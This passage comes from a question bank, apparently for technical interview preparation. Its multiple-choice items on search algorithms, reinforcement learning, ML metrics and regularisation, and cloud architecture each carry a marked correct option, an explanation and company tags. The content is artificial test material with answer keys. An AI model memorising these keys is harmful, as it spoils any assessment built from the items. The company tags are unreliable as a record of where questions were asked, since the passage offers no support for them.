            {"id": "B", "text": "Uniform-Cost Search (Dijkstra's Algorithm)"},
            {"id": "C", "text": "Depth-First Search (DFS)"},
            {"id": "D", "text": "Depth-Limited Search"}
        ],
        "correctOption": "B",
        "explanation": "BFS only guarantees shortest paths when all edges have identical unit weights (cost = 1). When edges have varying non-negative weights, Uniform-Cost Search (which expands nodes using a priority queue ordered by cumulative path cost `g(n)`) guarantees the minimum cost solution.",
        "keyTakeaway": "Uniform-Cost Search finds lowest-cost paths on weighted graphs by expanding nodes in order of cumulative cost.",
        "companies": ["Google", "Uber", "Apple Maps", "TCS"],
        "tags": ["uniform-cost-search", "dijkstra", "graph-search", "bfs"]
    },
    {
        "id": 56,
        "topic": "Artificial Intelligence",
        "subtopic": "Reinforcement Learning & Bellman Equation",
        "difficulty": "Advanced",
        "scenario": "In a Markov Decision Process (MDP) for an autonomous driving agent, the discount factor `gamma` is configured in the Bellman equation `V(s) = max_a sum [P(s'|s,a) * (R(s,a,s') + gamma * V(s'))]`.",
        "question": "What is the behavioral impact of setting `gamma = 0` versus `gamma = 0.99`?",
        "options": [
            {"id": "A", "text": "`gamma = 0` makes the agent completely myopic (considering only immediate rewards), while `gamma = 0.99` makes the agent farsighted (prioritizing long-term cumulative future rewards)."},
            {"id": "B", "text": "`gamma = 0` makes the agent explore 100% randomly."},
            {"id": "C", "text": "`gamma = 0.99` causes mathematical divergence to infinity."},
            {"id": "D", "text": "`gamma` has no effect on policy convergence."}
        ],
        "correctOption": "A",
        "explanation": "The discount factor `gamma` in [0, 1) weights the importance of future rewards. When `gamma = 0`, future state values `V(s')` are multiplied by 0, making the agent greedily prioritize instant reward. Values close to 1 ensure the agent accounts for actions that yield high rewards in distant future steps.",
        "keyTakeaway": "The discount factor gamma controls the trade-off between immediate gratification and long-term strategic returns in MDPs.",
        "companies": ["DeepMind", "Tesla", "OpenAI", "Microsoft"],
        "tags": ["reinforcement-learning", "mdp", "bellman-equation", "discount-factor"]
    },
    {
        "id": 57,
        "topic": "Artificial Intelligence",
        "subtopic": "Knowledge Representation & Inference",
        "difficulty": "Intermediate",
        "scenario": "An AI legal reasoning system uses First-Order Logic to infer rules. To prove a hypothesis `H` from Knowledge Base `KB`, the engine negates `H` (`not H`), adds it to `KB`, converts all formulas to Conjunctive Normal Form (CNF), and applies resolution until an empty clause is derived.",
        "question": "What standard logical proof technique is being employed?",
        "options": [
            {"id": "A", "text": "Proof by Resolution Refutation (Contradiction)"},
            {"id": "B", "text": "Inductive Learning"},
            {"id": "C", "text": "Abductive Reasoning"},
            {"id": "D", "text": "Modus Tollens elimination"}
        ],
        "correctOption": "A",
        "explanation": "Resolution Refutation proves `KB |= H` by showing that `KB and (not H)` is unsatisfiable. Repeatedly applying the resolution rule to CNF clauses produces new resolvents until a contradiction (the empty clause, box) is derived.",
        "keyTakeaway": "Resolution Refutation establishes logical entailment by proving the negated theorem leads to an empty clause contradiction.",
        "companies": ["IBM Watson", "Palantir", "Microsoft", "Accenture"],
        "tags": ["first-order-logic", "resolution-refutation", "knowledge-representation", "cnf"]
    },
    {
        "id": 58,
        "topic": "Artificial Intelligence",
        "subtopic": "Planning & State-Space",
        "difficulty": "Intermediate",
        "scenario": "An automated robotic warehouse uses PDDL (Planning Domain Definition Language) to plan pallet relocations. The state space contains millions of possible box combinations, causing forward state-space search to suffer from severe branch explosion.",
        "question": "Which search direction evaluates fewer irrelevant states when the goal state is specific and known (e.g., 'Box 104 on Loading Dock B')?",
        "options": [
            {"id": "A", "text": "Backward Search (Goal-Directed Regression Planning), which searches backwards from the goal state by only considering actions whose effects achieve a needed goal condition."},
            {"id": "B", "text": "Pure Random Walk."},
            {"id": "C", "text": "Exhaustive Depth-First Search with loop checking."},
            {"id": "D", "text": "Forward breadth search with unlimited depth."}
        ],
        "correctOption": "A",
        "explanation": "Regression Planning works backwards from the goal. By only considering operators that directly produce required preconditions, it ignores thousands of irrelevant forward actions (e.g. moving unrelated boxes elsewhere in the warehouse).",
        "keyTakeaway": "Backward regression planning avoids state-space explosion by only expanding actions relevant to satisfying goal conditions.",
        "companies": ["Amazon Robotics", "FedEx", "DHL", "Siemens"],
        "tags": ["automated-planning", "pddl", "state-space", "regression-search"]
    },
    {
        "id": 59,
        "topic": "Artificial Intelligence",
        "subtopic": "Genetic Algorithms & Premature Convergence",
        "difficulty": "Intermediate",
        "scenario": "A genetic algorithm optimizing aerodynamic wing structures converges in generation 5 to an identical population of mediocre wings and stops improving.",
        "question": "What is the primary cause of this premature convergence, and how is diversity restored?",
        "options": [
            {"id": "A", "text": "Loss of genetic diversity due to high selection pressure and insufficient mutation rate; fix by increasing the mutation probability or using tournament selection with lower pressure."},
            {"id": "B", "text": "Chromosomes are too long for RAM."},
            {"id": "C", "text": "Fitness functions must strictly be integers."},
            {"id": "D", "text": "Crossover must be completely disabled."}
        ],
        "correctOption": "A",
        "explanation": "Premature convergence occurs when super-fit individuals quickly dominate the gene pool before the search space is thoroughly explored. Raising the mutation rate introduces random new alleles, while fitness sharing or island models maintain diverse subpopulations.",
        "keyTakeaway": "Premature convergence in genetic algorithms is counteracted by increasing mutation and maintaining population diversity.",
        "companies": ["Airbus", "Boeing", "NASA", "Cognizant"],
        "tags": ["genetic-algorithms", "mutation-rate", "premature-convergence", "optimization"]
    },
    {
        "id": 60,
        "topic": "Artificial Intelligence",
        "subtopic": "Multi-Agent Systems & Nash Equilibrium",
        "difficulty": "Advanced",
        "scenario": "In an autonomous ride-sharing marketplace, two competing pricing bots set surge pricing simultaneously. Each bot seeks to maximize its own profit given the competitor's anticipated price.",
        "question": "What game-theoretic state is reached when neither agent can unilaterally change its pricing strategy to improve its own profit?",
        "options": [
            {"id": "A", "text": "Nash Equilibrium"},
            {"id": "B", "text": "Pareto Inefficiency"},
            {"id": "C", "text": "Zero-Sum Deadlock"},
            {"id": "D", "text": "Dominant Strategy Collapse"}
        ],
        "correctOption": "A",
        "explanation": "A Nash Equilibrium is a state in non-cooperative game theory where each player has chosen a strategy and no player has an incentive to unilaterally deviate from their chosen strategy, assuming all other players keep their strategies unchanged.",
        "keyTakeaway": "In a Nash Equilibrium, no participant can improve their payoff by unilaterally altering their choice.",
        "companies": ["Uber", "Lyft", "Google", "Amazon"],
        "tags": ["game-theory", "nash-equilibrium", "multi-agent", "surge-pricing"]
    },

    # =========================================================================
    # TOPIC 7: MACHINE LEARNING (Q61 - Q70)
    # =========================================================================
    {
        "id": 61,
        "topic": "Machine Learning",
        "subtopic": "Evaluation Metrics on Imbalanced Data",
        "difficulty": "Intermediate",
        "scenario": "A bank trains a credit card fraud detection model on a dataset where 99.8% of transactions are legitimate and 0.2% are fraudulent. The baseline model achieves 99.8% classification accuracy, yet allows thousands of fraud cases to pass undetected.",
        "question": "Why is accuracy a misleading metric for imbalanced data, and which metric should guide model evaluation instead?",
        "options": [
            {"id": "A", "text": "A naive model predicting 'Legitimate' for every transaction achieves 99.8% accuracy. Evaluate using Precision, Recall, and the Precision-Recall AUC (PR-AUC) curve instead."},
            {"id": "B", "text": "Accuracy only works for regression problems."},
            {"id": "C", "text": "The learning rate was too high."},
            {"id": "D", "text": "Evaluate using Mean Absolute Error (MAE)."}
        ],
        "correctOption": "A",
        "explanation": "In severe class imbalance (99.8% negative vs 0.2% positive), a dummy classifier predicting the majority class trivially scores 99.8% accuracy while failing 100% of frauds. PR-AUC and Recall (Sensitivity) measure how many actual frauds were caught and how reliable positive alerts are.",
        "keyTakeaway": "On imbalanced datasets, accuracy is deceptive; prioritize Precision, Recall, F1-score, and PR-AUC.",
        "companies": ["Stripe", "Visa", "Mastercard", "Payoda"],
        "tags": ["class-imbalance", "precision-recall", "pr-auc", "fraud-detection"]
    },
    {
        "id": 62,
        "topic": "Machine Learning",
        "subtopic": "Bias-Variance Tradeoff & Learning Curves",
        "difficulty": "Intermediate",
        "scenario": "During model training, the training loss steadily drops to near zero, while the validation loss drops initially and then steeply rises as epochs increase.",
        "question": "What is occurring, and what is the diagnosis in terms of the Bias-Variance tradeoff?",
        "options": [
            {"id": "A", "text": "High Bias (Underfitting); the model is too simple."},
            {"id": "B", "text": "High Variance (Overfitting); the model is memorizing training noise and failing to generalize to unseen validation data."},
            {"id": "C", "text": "The model has achieved global convergence."},
            {"id": "D", "text": "The dataset contains no features."}
        ],
        "correctOption": "B",
        "explanation": "Divergence where training error approaches 0 while validation error climbs is the hallmark of High Variance (Overfitting). The model memorizes training set peculiarities and noise rather than generalizable underlying patterns. Mitigate using Dropout, L2 regularization, early stopping, or more training data.",
        "keyTakeaway": "Diverging training and validation loss curves indicate high variance (overfitting); apply regularization or early stopping.",
        "companies": ["Google", "Amazon", "Meta", "Microsoft"],
        "tags": ["bias-variance", "overfitting", "learning-curves", "validation-loss"]
    },
    {
        "id": 63,
        "topic": "Machine Learning",
        "subtopic": "Data Preprocessing & Data Leakage",
        "difficulty": "Advanced",
        "scenario": "A junior data scientist applies `StandardScaler().fit_transform(X)` to the entire dataset of 100,000 rows. Afterward, they perform `train_test_split(X, y, test_size=0.2)`. Cross-validation scores look stellar, but production performance degrades significantly.",
        "question": "What critical data preparation error was committed?",
        "options": [
            {"id": "A", "text": "Data Leakage: Information (mean and variance) from the test set leaked into the training set during scaling. They must split first, then run `fit_transform` on train data only, and `transform` on test data."},
            {"id": "B", "text": "StandardScaler can only be used on boolean features."},
            {"id": "C", "text": "The test size must always be exactly 50%."},
            {"id": "D", "text": "Features should never be scaled before training."}
        ],
        "correctOption": "A",
        "explanation": "Data leakage occurs when data outside the training set influences the model. By fitting the scaler on the full dataset, test set means and standard deviations leak into the training process, producing unrealistically optimistic validation metrics that collapse in production.",
        "keyTakeaway": "Always split data into train and test before fitting scalers, encoders, or imputers to prevent data leakage.",
        "companies": ["Amazon", "Uber", "Cognizant", "TCS"],
        "tags": ["data-leakage", "feature-scaling", "train-test-split", "best-practices"]
    },
    {
        "id": 64,
        "topic": "Machine Learning",
        "subtopic": "Regularization Techniques (L1 vs L2)",
        "difficulty": "Intermediate",
        "scenario": "A high-dimensional genomic dataset contains 50,000 features, but only an unknown small subset of 50 genes are biologically relevant to disease onset. The engineer needs a linear model that automatically performs feature selection by shrinking irrelevant coefficients strictly to zero.",
        "question": "Which regularization technique produces sparse weight vectors with exact zero coefficients?",
        "options": [
            {"id": "A", "text": "L1 Regularization (Lasso)"},
            {"id": "B", "text": "L2 Regularization (Ridge)"},
            {"id": "C", "text": "Dropout with rate 0.9"},
            {"id": "D", "text": "Batch Normalization"}
        ],
        "correctOption": "A",
        "explanation": "L1 regularization adds the penalty `lambda * sum(|w_i|)` to the loss function. Geometrically, its diamond-shaped constraint boundary intersects cost contours on the axes, driving non-informative feature weights strictly to 0, functioning as an automated feature selector. L2 (Ridge) shrinks weights close to zero, but rarely exactly zero.",
        "keyTakeaway": "L1 (Lasso) penalty forces coefficients to exact zero, creating sparse models for automated feature selection.",
        "companies": ["Pfizer", "Microsoft", "Google", "Infosys"],
        "tags": ["l1-l2", "lasso-ridge", "regularization", "feature-selection"]
    },
    {
        "id": 65,
        "topic": "Machine Learning",
        "subtopic": "Tree-based Models & Ensemble Learning",
        "difficulty": "Intermediate",
        "scenario": "A single Decision Tree model achieves 100% accuracy on training data but only 68% on testing data. The engineer switches to a Random Forest with 500 trees, improving test accuracy to 89%.",
        "question": "Why does a Random Forest generalize so much better than an individual deep decision tree?",
        "options": [
            {"id": "A", "text": "Bagging (Bootstrap Aggregation) and feature subsampling decorrelate individual trees; averaging their predictions reduces variance without increasing bias."},
            {"id": "B", "text": "Random Forest eliminates the need for test data."},
            {"id": "C", "text": "Random Forest uses gradient descent backpropagation across trees."},
            {"id": "D", "text": "Random Forest converts decision trees into support vector machines."}
        ],
        "correctOption": "A",
        "explanation": "Individual deep decision trees have high variance and overfit training noise. Random Forest trains multiple trees on bootstrap samples of the data and restricts split considerations to random feature subsets. Averaging uncorrelated trees cancels individual variance while preserving overall accuracy.",
        "keyTakeaway": "Random Forests reduce variance through bagging and feature subsampling, stabilizing predictions without raising bias.",
        "companies": ["Amazon", "Zoho", "Accenture", "Freshworks"],
        "tags": ["random-forest", "decision-trees", "bagging", "ensemble-learning"]
    },
    {
        "id": 66,
        "topic": "Machine Learning",
        "subtopic": "Unsupervised Clustering & K-Means",
        "difficulty": "Intermediate",
        "scenario": "An e-commerce platform clusters customer purchasing behavior using K-Means. Feature 1 is `annual_income` (ranging from $20,000 to $500,000). Feature 2 is `app_logins_per_week` (ranging from 1 to 10). The resulting clusters reflect only annual income, ignoring login activity.",
        "question": "What is the reason for this distortion, and how must it be resolved?",
        "options": [
            {"id": "A", "text": "K-Means relies on Euclidean distance; large magnitude features dominate the metric. Features must be standardized (e.g. `StandardScaler`) prior to clustering."},
            {"id": "B", "text": "K-Means only works on categorical variables."},
            {"id": "C", "text": "The number of clusters K was set to an odd number."},
            {"id": "D", "text": "Income should be converted into Roman numerals."}
        ],
        "correctOption": "A",
        "explanation": "K-Means computes Euclidean distance `sqrt((x1 - x2)^2 + (y1 - y2)^2)`. A difference of $10,000 in income dwarfs a difference of 5 app logins by millions when squared. Unscaled features render smaller magnitude features completely irrelevant.",
        "keyTakeaway": "Distance-based algorithms (K-Means, KNN, SVM, PCA) require feature scaling to prevent high-magnitude features from dominating.",
        "companies": ["Walmart", "Amazon", "Target", "Payoda"],
        "tags": ["k-means", "clustering", "feature-scaling", "euclidean-distance"]
    },
    {
        "id": 67,
        "topic": "Machine Learning",
        "subtopic": "Deep Learning & Activation Functions",
        "difficulty": "Intermediate",
        "scenario": "A 20-layer deep neural network using Sigmoid activation functions `sigma(z) = 1 / (1 + e^-z)` fails to train; weight updates in the earliest layers are practically zero after thousands of iterations.",
        "question": "What fundamental problem caused early layer weights to freeze, and which activation function mitigates this?",
        "options": [
            {"id": "A", "text": "Vanishing Gradient Problem; the derivative of Sigmoid caps at 0.25, so multiplying through 20 layers exponentially diminishes gradients. Mitigate by using ReLU (Rectified Linear Unit)."},
            {"id": "B", "text": "Exploding Gradient Problem; mitigate by removing bias terms."},
            {"id": "C", "text": "Dead Neuron Problem caused by learning rates exceeding 100."},
            {"id": "D", "text": "Convolutional stride mismatches."}
        ],
        "correctOption": "A",
        "explanation": "During backpropagation, gradients propagate backward via the chain rule. Because `d/dz(sigmoid)` has a maximum value of 0.25 (and approaches 0 for large |z|), multiplying 20 small fractions shrinks gradients to near zero before reaching early layers. ReLU (`max(0, z)`) has a constant derivative of 1 for positive inputs, eliminating vanishing gradients.",
        "keyTakeaway": "Sigmoid causes vanishing gradients in deep networks. ReLU maintains a gradient of 1 for positive activations, allowing deep backpropagation.",
        "companies": ["Google", "Meta", "NVIDIA", "Microsoft"],
        "tags": ["vanishing-gradient", "activation-functions", "relu", "deep-learning"]
    },
    {
        "id": 68,
        "topic": "Machine Learning",
        "subtopic": "Gradient Boosting (XGBoost / LightGBM)",
        "difficulty": "Advanced",
        "scenario": "A team transitions their tabular prediction pipeline from Random Forest to XGBoost. The validation score initially improves, but as `n_estimators` reaches 1,000 with a learning rate of 0.3, the model begins severely overfitting.",
        "question": "Unlike Random Forest where adding more trees does not cause overfitting, why does Gradient Boosting overfit with too many trees, and how should it be tuned?",
        "options": [
            {"id": "A", "text": "Gradient Boosting fits each new tree to the residual errors of preceding trees sequentially; too many trees will eventually memorize noise. Tune using Early Stopping on validation loss and a lower learning rate (shrinkage)."},
            {"id": "B", "text": "Gradient Boosting uses random weight sampling."},
            {"id": "C", "text": "XGBoost requires GPUs to prevent overfitting."},
            {"id": "D", "text": "Trees in XGBoost are unpruned by default."}
        ],
        "correctOption": "A",
        "explanation": "Random Forest builds independent trees in parallel; adding more trees simply smooths the variance asymptote without overfitting. In contrast, Gradient Boosting is sequential: each successive tree focuses specifically on correcting the remaining residual errors of previous trees. Left unchecked, it will eventually fit the noise of individual training points.",
        "keyTakeaway": "Boosting models overfit if tree count is too high; use early stopping and low learning rates to control capacity.",
        "companies": ["Amazon", "Uber", "Kaggle", "Deloitte"],
        "tags": ["xgboost", "gradient-boosting", "overfitting", "early-stopping"]
    },
    {
        "id": 69,
        "topic": "Machine Learning",
        "subtopic": "Precision vs Recall Trade-Off",
        "difficulty": "Beginner",
        "scenario": "An AI system is deployed in a hospital for early malignant tumor screening from X-ray scans. A false negative (missing a tumor) can lead to patient death, while a false positive (flagging a benign spot) merely results in a safe follow-up biopsy.",
        "question": "Which metric should the machine learning threshold be calibrated to maximize?",
        "options": [
            {"id": "A", "text": "Recall (Sensitivity), to ensure as close to 100% of actual positive cancer cases are detected."},
            {"id": "B", "text": "Precision, to ensure no false alarms are generated."},
            {"id": "C", "text": "Specificity only."},
            {"id": "D", "text": "Cosine similarity."}
        ],
        "correctOption": "A",
        "explanation": "Recall is `TP / (TP + FN)`. When false negatives carry lethal consequences (medical diagnosis, critical security breaches), the decision threshold must be adjusted to maximize Recall, accepting lower Precision (more follow-up checks) to ensure virtually zero missed cases.",
        "keyTakeaway": "When false negatives have high costs (healthcare, fraud, safety), optimize the model threshold for high Recall.",
        "companies": ["Philips", "GE Healthcare", "Google Health", "Siemens"],
        "tags": ["precision-recall", "sensitivity", "medical-ml", "decision-threshold"]
    },
    {
        "id": 70,
        "topic": "Machine Learning",
        "subtopic": "Dimensionality Reduction (PCA)",
        "difficulty": "Intermediate",
        "scenario": "A computer vision model processes 10,000-dimensional raw pixel vectors. To accelerate training without losing informative variance, the team applies Principal Component Analysis (PCA) to reduce dimensions to 100.",
        "question": "What mathematical criterion does PCA maximize when projecting high-dimensional data onto orthogonal principal axes?",
        "options": [
            {"id": "A", "text": "Variance of the projected data while minimizing reconstruction error."},
            {"id": "B", "text": "Class separation margin (similar to SVM)."},
            {"id": "C", "text": "Non-linear entropy."},
            {"id": "D", "text": "Sum of absolute coordinate values."}
        ],
        "correctOption": "A",
        "explanation": "PCA finds orthogonal eigenvectors (principal components) along which data variance is maximized. Projecting onto these directions preserves the maximum possible spread of the original dataset while minimizing the squared reconstruction error between original and projected points.",
        "keyTakeaway": "PCA finds orthogonal axes of maximal variance, compressing dimensional volume while preserving information spread.",
        "companies": ["Apple", "Google", "Microsoft", "TCS"],
        "tags": ["pca", "dimensionality-reduction", "unsupervised-learning", "variance"]
    },

    # =========================================================================
    # TOPIC 8: CLOUD COMPUTING (Q71 - Q80)
    # =========================================================================
    {
        "id": 71,
        "topic": "Cloud Computing",
        "subtopic": "Serverless Architecture & Cold Starts",
        "difficulty": "Intermediate",
        "scenario": "A fintech application migrates its payment microservice to AWS Lambda / Google Cloud Functions. Users report that the first transaction of the morning takes 4.5 seconds to complete, while all subsequent requests take only 60 milliseconds.",
        "question": "What is the technical cause of this first-request latency spike, and how can it be mitigated in production?",
        "options": [
            {"id": "A", "text": "Cold Start latency: the cloud platform must initialize a new container, download the runtime environment, and load application dependencies. Mitigate by provisioning concurrency (warm instances) or keeping container images lean."},
            {"id": "B", "text": "The database was asleep and needed rebooting."},
            {"id": "C", "text": "DNS records expire every morning at 6 AM."},
            {"id": "D", "text": "Serverless functions only support single-threaded execution."}
        ],
        "correctOption": "A",
        "explanation": "When a serverless function receives a request after being idle, the cloud provider provisions a microVM/container, downloads code, starts the runtime (JVM/Node/Python), and executes initialization blocks. Provisioned Concurrency pre-warms container instances, eliminating cold-start delays.",
        "keyTakeaway": "Serverless cold starts occur during initial container initialization; provisioned concurrency pre-warms instances for latency-critical paths.",
        "companies": ["AWS", "Google Cloud", "Microsoft Azure", "Payoda"],
        "tags": ["serverless", "aws-lambda", "cold-start", "cloud-architecture"]
    },
    {
        "id": 72,
        "topic": "Cloud Computing",
        "subtopic": "Microservices Resiliency (Circuit Breaker)",
        "difficulty": "Intermediate",
        "scenario": "In a distributed e-commerce architecture, the `OrderService` calls the external `CurrencyConversionService` synchronously. The currency service experiences an outage and stops responding. Within 30 seconds, all worker threads in `OrderService` become exhausted waiting on socket timeouts, taking down the entire shopping cart.",
        "question": "Which cloud resiliency pattern prevents this cascading failure by failing fast when a downstream dependency is unhealthy?",
        "options": [
            {"id": "A", "text": "Circuit Breaker Pattern"},
            {"id": "B", "text": "Saga Pattern"},
            {"id": "C", "text": "CQRS (Command Query Responsibility Segregation)"},
            {"id": "D", "text": "Ambassador Pattern"}
        ],
        "correctOption": "A",
        "explanation": "The Circuit Breaker pattern (implemented in Resilience4j, Envoy, Istio) monitors failure rates. When downstream failures cross a threshold, the circuit 'opens', immediately failing fast or returning fallback responses without blocking threads on timeouts. Once healthy, it enters 'half-open' and resumes traffic.",
        "keyTakeaway": "Circuit Breakers prevent cascading outages by failing fast when downstream services become unresponsive.",
        "companies": ["Netflix", "Amazon", "Uber", "Zoho"],
        "tags": ["circuit-breaker", "resilience", "microservices", "cascading-failure"]
    },
    {
        "id": 73,
        "topic": "Cloud Computing",
        "subtopic": "Kubernetes Autoscaling & Flapping",
        "difficulty": "Advanced",
        "scenario": "A Kubernetes Horizontal Pod Autoscaler (HPA) scales pods from 5 to 50 during a CPU spike. As soon as the 50 pods start, total CPU utilization drops below the threshold, so HPA immediately scales down to 5. The 5 pods are overloaded again, repeating a continuous scale-up and scale-down cycle every 2 minutes.",
        "question": "What is this autoscaler behavior called, and which configuration stabilizes it?",
        "options": [
            {"id": "A", "text": "Autoscaler Thrashing / Flapping; stabilize by configuring scale-down stabilization windows (`stabilizationWindowSeconds`) and cooling periods in the HPA behavior policy."},
            {"id": "B", "text": "Node Eviction; stabilize by deleting the Kubernetes cluster."},
            {"id": "C", "text": "OOMKilled cycle; stabilize by removing CPU limits."},
            {"id": "D", "text": "DNS flapping; stabilize by disabling CoreDNS."}
        ],
        "correctOption": "A",
        "explanation": "Autoscaler Flapping occurs when rapid changes in metric values trigger rapid alternating scale-up and scale-down actions. Kubernetes HPA provides `behavior.scaleDown.stabilizationWindowSeconds` (typically 300 seconds), ensuring scale-down only proceeds if metrics stay low across an extended observation window.",
        "keyTakeaway": "Configure stabilization windows and cooldown periods on autoscalers to prevent disruptive flapping cycles.",
        "companies": ["Google", "Red Hat", "Amazon", "Microsoft"],
        "tags": ["kubernetes", "hpa", "autoscaling", "flapping"]
    },
    {
        "id": 74,
        "topic": "Cloud Computing",
        "subtopic": "High Availability & Multi-AZ Failover",
        "difficulty": "Intermediate",
        "scenario": "An enterprise relational database runs in AWS RDS with Multi-AZ deployment enabled. An unexpected hardware failure knocks out the primary database instance in Availability Zone A (AZ-a).",
        "question": "What automated sequence of actions occurs during the Multi-AZ failover?",
        "options": [
            {"id": "A", "text": "RDS automatically flips the canonical database DNS record (CNAME) to point to the synchronous standby replica in AZ-b; failover completes in 60-120 seconds with zero data loss."},
            {"id": "B", "text": "The database restores from last night's S3 snapshot, losing up to 24 hours of data."},
            {"id": "C", "text": "The entire VPC is terminated and recreated in another cloud region."},
            {"id": "D", "text": "Application servers must be manually reconfigured with a new IP address."}
        ],
        "correctOption": "A",
        "explanation": "Multi-AZ uses synchronous physical replication between the primary and standby instances in two separate physical data centers. When the primary fails, AWS updates the DNS CNAME record of the DB endpoint to route to the standby instance, ensuring automated recovery with zero data loss (RPO = 0).",
        "keyTakeaway": "Multi-AZ replication maintains a synchronous standby; failover swaps the DNS CNAME automatically without changing connection strings.",
        "companies": ["AWS", "Microsoft", "Salesforce", "Accenture"],
        "tags": ["multi-az", "high-availability", "database-failover", "cloud"]
    },
    {
        "id": 75,
        "topic": "Cloud Computing",
        "subtopic": "Storage Tiers & Lifecycle Management",
        "difficulty": "Beginner",
        "scenario": "A medical imaging platform generates 50TB of patient scans monthly. Regulatory law mandates storing scans for 7 years. 95% of scan accesses occur within the first 30 days after creation; after that, scans are accessed less than once a year.",
        "question": "Which cloud storage lifecycle strategy minimizes monthly operational expenditure while remaining compliant?",
        "options": [
            {"id": "A", "text": "Store in S3 Standard for 30 days, transition to S3 Glacier Flexible / Deep Archive after 30 days via automated lifecycle rules, and delete after 7 years."},
            {"id": "B", "text": "Keep all 50TB monthly files in hot S3 Standard permanently."},
            {"id": "C", "text": "Download all files onto local office USB hard drives."},
            {"id": "D", "text": "Store files in ephemeral EC2 instance store volumes."}
        ],
        "correctOption": "A",
        "explanation": "Cloud object storage (S3, GCS, Azure Blob) offers tiered storage: Standard for frequent access (~$0.023/GB) and Archive/Glacier Deep Archive for long-term retention (~$0.00099/GB, over 90% cheaper). Automated lifecycle rules transition objects as they age, slashing storage costs.",
        "keyTakeaway": "Use cloud storage lifecycle policies to transition infrequently accessed compliance data to archival tiers.",
        "companies": ["Amazon", "Google Cloud", "Microsoft", "Cognizant"],
        "tags": ["cloud-storage", "s3-glacier", "lifecycle-management", "cost-optimization"]
    },
    {
        "id": 76,
        "topic": "Cloud Computing",
        "subtopic": "Disaster Recovery (RTO vs RPO)",
        "difficulty": "Intermediate",
        "scenario": "A financial bank specifies in its business continuity SLA: 'In the event of a catastrophic regional datacenter loss, system operations must be restored within 15 minutes, and maximum allowable transaction data loss must not exceed 0 seconds.'",
        "question": "What are the exact RTO and RPO metrics for this bank, and which DR strategy is required?",
        "options": [
            {"id": "A", "text": "RTO = 15 minutes, RPO = 0 seconds; requires Active-Active Multi-Region deployment with synchronous replication."},
            {"id": "B", "text": "RTO = 0 seconds, RPO = 15 minutes; requires tape backups."},
            {"id": "C", "text": "RTO = 24 hours, RPO = 1 hour; requires Pilot Light DR."},
            {"id": "D", "text": "RTO and RPO both equal 1 day."}
        ],
        "correctOption": "A",
        "explanation": "Recovery Time Objective (RTO) is the duration of downtime to restore business operations (15 minutes). Recovery Point Objective (RPO) is the maximum acceptable data loss measured in time (0 seconds = zero data loss). An RPO of 0 demands synchronous multi-site data replication.",
        "keyTakeaway": "RTO is time to restore service; RPO is acceptable data loss. An RPO of 0 requires synchronous replication.",
        "companies": ["JPMorgan Chase", "AWS", "Deloitte", "IBM"],
        "tags": ["disaster-recovery", "rto", "rpo", "business-continuity"]
    },
    {
        "id": 77,
        "topic": "Cloud Computing",
        "subtopic": "API Gateway & Rate Limiting",
        "difficulty": "Intermediate",
        "scenario": "A public SaaS API experiences traffic surges that overwhelm backend database connection pools. The architect needs to enforce a global tier rate limit of 100 requests per minute per API key, allowing brief bursts of up to 150 requests.",
        "question": "Which rate limiting algorithm is standard in cloud API Gateways to support burst allowances while enforcing long-term limits?",
        "options": [
            {"id": "A", "text": "Token Bucket or Leaky Bucket Algorithm"},
            {"id": "B", "text": "Linear Regression"},
            {"id": "C", "text": "Fixed Window Counter without buffers"},
            {"id": "D", "text": "Bubble Sort queue"}
        ],
        "correctOption": "A",
        "explanation": "The Token Bucket algorithm adds tokens at a constant rate (e.g. 100 tokens/min). Requests consume a token. If the bucket capacity is 150, clients can burst up to 150 requests immediately as long as tokens are available, while the steady-state consumption is capped at the refill rate.",
        "keyTakeaway": "Token Bucket algorithms accommodate bursty traffic while enforcing average rate limits at API Gateways.",
        "companies": ["Cloudflare", "Stripe", "Amazon", "Twilio"],
        "tags": ["api-gateway", "rate-limiting", "token-bucket", "cloud"]
    },
    {
        "id": 78,
        "topic": "Cloud Computing",
        "subtopic": "Shared Responsibility Model",
        "difficulty": "Beginner",
        "scenario": "A startup hosts its application on an AWS EC2 Virtual Machine (IaaS). A hacker breaches the server because the operating system was not patched for the Dirty COW Linux kernel vulnerability for two years.",
        "question": "Under the Cloud Shared Responsibility Model, who was responsible for patching the guest operating system?",
        "options": [
            {"id": "A", "text": "The Customer (the startup); in IaaS, the cloud provider manages security OF the cloud (physical hardware, host hypervisor), while the customer is responsible for security IN the cloud (guest OS, patches, firewall rules)."},
            {"id": "B", "text": "The Cloud Provider (AWS)."},
            {"id": "C", "text": "The Linux Foundation."},
            {"id": "D", "text": "The Domain Registrar."}
        ],
        "correctOption": "A",
        "explanation": "In Infrastructure-as-a-Service (IaaS), the cloud provider is responsible for physical data center security, hardware, and hypervisors. The customer owns everything from the guest operating system upward: OS patches, installed software, application security, IAM credentials, and network firewall configuration.",
        "keyTakeaway": "In IaaS, customers are strictly responsible for guest OS patching and application-layer security.",
        "companies": ["AWS", "Microsoft Azure", "Google Cloud", "Capgemini"],
        "tags": ["shared-responsibility", "iaas", "cloud-security", "compliance"]
    },
    {
        "id": 79,
        "topic": "Cloud Computing",
        "subtopic": "Distributed Caching & Cache Stampede",
        "difficulty": "Advanced",
        "scenario": "A viral news website caches its homepage rendered HTML in Redis with a 10-minute TTL. At the exact second the cache key expires, 20,000 concurrent requests all discover a cache miss simultaneously and hit the backend PostgreSQL database together, crashing the database.",
        "question": "What is this phenomenon called, and which caching strategy mitigates it?",
        "options": [
            {"id": "A", "text": "Cache Stampede (Thundering Herd Problem); mitigate using Mutex locking (single flight refresh) or Probabilistic Early Expiration (XFetch algorithm)."},
            {"id": "B", "text": "Cache Penetration; mitigate by disabling database indexing."},
            {"id": "C", "text": "Cache Invalidation Error; mitigate by removing the cache layer."},
            {"id": "D", "text": "Redis Memory Fragmentation; mitigate by increasing RAM."}
        ],
        "correctOption": "A",
        "explanation": "A Cache Stampede occurs when an intensely accessed hot key expires, causing massive parallel cache misses that flood the underlying database. Solutions include Mutex locks (only the first thread acquires a lock to recompute the value while others wait) or background pre-warming prior to key expiration.",
        "keyTakeaway": "Prevent Cache Stampedes on hot keys using distributed locks or background probabilistic re-computation before TTL expires.",
        "companies": ["Reddit", "Twitter", "Amazon", "Meta"],
        "tags": ["cache-stampede", "thundering-herd", "redis", "distributed-systems"]
    },
    {
        "id": 80,
        "topic": "Cloud Computing",
        "subtopic": "Serverless Databases & Connection Pooling",
        "difficulty": "Intermediate",
        "scenario": "A mobile application uses AWS Lambda to process user events. During peak traffic, Lambda scales up to 1,000 concurrent container instances. Each instance opens a direct connection to a PostgreSQL database, immediately exhausting the database's `max_connections = 200` limit and crashing requests.",
        "question": "Which architecture pattern resolves connection starvation caused by ephemeral serverless scaling?",
